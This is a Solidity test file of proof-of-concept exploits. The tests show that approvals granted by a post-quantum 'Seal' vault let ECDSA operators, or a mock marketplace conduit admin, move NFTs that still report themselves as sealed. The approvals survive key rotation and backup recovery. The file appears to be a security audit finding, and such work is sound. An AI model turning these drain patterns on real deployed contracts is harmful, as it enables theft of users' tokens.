// SPDX-License-Identifier: MIT
pragma solidity 0.8.36;

import {IERC721} from "@openzeppelin/contracts/token/ERC721/IERC721.sol";
import {Base} from "../Base.t.sol";
import {Seal} from "../../src/seal/Seal.sol";

/// Minimal model of a marketplace transfer proxy run by an admin key (the shape of Seaport's
/// Conduit + ConduitController.updateChannel, Blur's ExecutionDelegate.approveContract, or
/// LooksRare's TransferManager.allowOperator). Users approve the proxy once; the proxy moves
/// tokens for any "channel" the admin has opened. The admin is an ordinary ECDSA account.
contract MiniConduit {
    address public immutable admin;
    mapping(address => bool) public channelOpen;

    constructor(address admin_) {
        admin = admin_;
    }

    function updateChannel(address channel, bool open) external {
        require(msg.sender == admin, "not admin");
        channelOpen[channel] = open;
    }

    function transferERC721(address token, address from, address to, uint256 id) external {
        require(channelOpen[msg.sender], "channel closed");
        IERC721(token).transferFrom(from, to, id);
    }
}

/// PoC: approvals granted by a Seal let ECDSA-controlled operators move sealed Boys with no
/// Falcon signature. The Boys keep reporting "sealed" (isSealed, art, metadata) throughout, and
/// neither key rotation nor backup recovery revokes the approval.
contract SealedBoyMovesViaSealApprovals is Base {
    address hotEoa = makeAddr("hot ECDSA operator");
    address thief = makeAddr("thief");

    function _setApprovalForAll(Seal seal, bytes memory pk, address op) internal {
        _exec(seal, pk, _call(address(boys), 0, abi.encodeCall(IERC721.setApprovalForAll, (op, true))), 0);
    }

    function _sealedMetadata(uint256 id) internal view returns (string memory) {
        address holder = boys.ownerOf(id);
        return renderer.tokenURI(id, boys.seedOf(id), true, Seal(payable(holder)).keyHash(), canary.fallenMask());
    }

    /// 1) One Falcon-signed approval to an ECDSA hot key; 2) the key is rotated; 3) a Boy is sealed
    /// later. The hot key then moves all three sealed Boys; the Seal's nonce never changes.
    function test_poc_ecdsaOperatorMovesSealedBoys_afterRotation_andForBoysSealedLater() public {
        Seal seal = _aliceSeal();
        _mint(address(seal), 2); // Boys #1, #2 minted straight into the Seal (sealed)

        _setApprovalForAll(seal, alicePk, hotEoa); // the only PQ signature involved

        // Alice rotates her Falcon key and believes the Seal is clean.
        bytes memory newPk = bytes("alice rotated falcon key");
        bytes memory pop = _possession(seal, newPk);
        _exec(seal, alicePk, _call(address(seal), 0, abi.encodeCall(Seal.rotateKey, (newPk, pop))), 0);
        assertEq(seal.keyHash(), keccak256(newPk));
        assertTrue(boys.isApprovedForAll(address(seal), hotEoa), "approval survived rotateKey");

        // Boy #3 is sealed later; the operator approval covers it too.
        _mint(address(seal), 1);

        for (uint256 id = 1; id <= 3; ++id) {
            assertTrue(boys.isSealed(id));
            // on-chain metadata/art claim "SEALED ... move only with a post-quantum signature"
            assertEq(boys.tokenURI(id), _sealedMetadata(id));
        }

        uint256 nonceBefore = seal.nonce();
        for (uint256 id = 1; id <= 3; ++id) {
            vm.prank(hotEoa); // plain ECDSA transaction, no Falcon signature
            boys.transferFrom(address(seal), thief, id);
            assertEq(boys.ownerOf(id), thief);
        }
        assertEq(seal.nonce(), nonceBefore, "no Falcon-signed execute happened");
        assertEq(boys.balanceOf(address(seal)), 0);
    }

    /// README step 5 path: Seals approve a marketplace transfer proxy to list. Whoever holds the
    /// proxy's ECDSA admin key (stolen classically, or recovered by a quantum attacker) opens a
    /// channel and sweeps every sealed Boy from every Seal that approved it.
    function test_poc_conduitAdminSweepsSealedBoysFromManySeals() public {
        address conduitAdmin = makeAddr("marketplace conduit admin (ECDSA)");
        MiniConduit conduit = new MiniConduit(conduitAdmin);

        Seal aliceSeal = _aliceSeal();
        bytes memory bobPk = bytes("bob falcon public key");
        Seal bobSeal = _sealFor(bobPk, bytes("bob slh-dsa backup public key"));
        _mint(address(aliceSeal), 2); // #1, #2
        _mint(address(bobSeal), 2); // #3, #4

        _setApprovalForAll(aliceSeal, alicePk, address(conduit));
        _setApprovalForAll(bobSeal, bobPk, address(conduit));
        uint256 aliceNonce = aliceSeal.nonce();
        uint256 bobNonce = bobSeal.nonce();

        // Attacker controls the admin key: open a channel, drain.
        address attackerChannel = makeAddr("attacker channel");
        vm.prank(conduitAdmin);
        conduit.updateChannel(attackerChannel, true);

        for (uint256 id = 1; id <= 4; ++id) {
            assertTrue(boys.isSealed(id));
            address from = id <= 2 ? address(aliceSeal) : address(bobSeal);
            vm.prank(attackerChannel);
            conduit.transferERC721(address(boys), from, thief, id);
            assertEq(boys.ownerOf(id), thief);
        }
        assertEq(aliceSeal.nonce(), aliceNonce);
        assertEq(bobSeal.nonce(), bobNonce);
    }

    /// An approval planted earlier (e.g. by someone who briefly held the Falcon key, or a phishing
    /// batch) survives a full 7-day backup recovery to a fresh key.
    function test_poc_approvalSurvivesBackupRecovery() public {
        Seal seal = _aliceSeal();
        _mint(address(seal), 1);
        _setApprovalForAll(seal, alicePk, hotEoa);

        bytes memory newPk = bytes("alice recovered falcon key");
        bytes32 digest = seal.recoveryDigest(keccak256(newPk), seal.recoveryNonce());
        bytes memory bsig = slh.sign(aliceBackupPk, abi.encodePacked(digest));
        seal.startRecovery(keccak256(newPk), aliceBackupPk, bsig);
        vm.warp(vm.getBlockTimestamp() + 7 days);
        bytes memory pop = _possession(seal, newPk);
        seal.finishRecovery(newPk, pop);
        assertEq(seal.keyHash(), keccak256(newPk));

        assertTrue(boys.isSealed(1));
        uint256 nonceBefore = seal.nonce();
        vm.prank(hotEoa);
        boys.transferFrom(address(seal), thief, 1);
        assertEq(boys.ownerOf(1), thief);
        assertEq(seal.nonce(), nonceBefore);
    }

    /// Per-token approval variant: the Boy still reports sealed while an ECDSA spender can move it.
    function test_poc_perTokenApprovalMovesSealedBoy() public {
        Seal seal = _aliceSeal();
        _mint(address(seal), 1);
        _exec(seal, alicePk, _call(address(boys), 0, abi.encodeCall(IERC721.approve, (hotEoa, 1))), 0);
        assertTrue(boys.isSealed(1));
        uint256 nonceBefore = seal.nonce();
        vm.prank(hotEoa);
        boys.safeTransferFrom(address(seal), thief, 1);
        assertEq(boys.ownerOf(1), thief);
        assertEq(seal.nonce(), nonceBefore);
    }
}
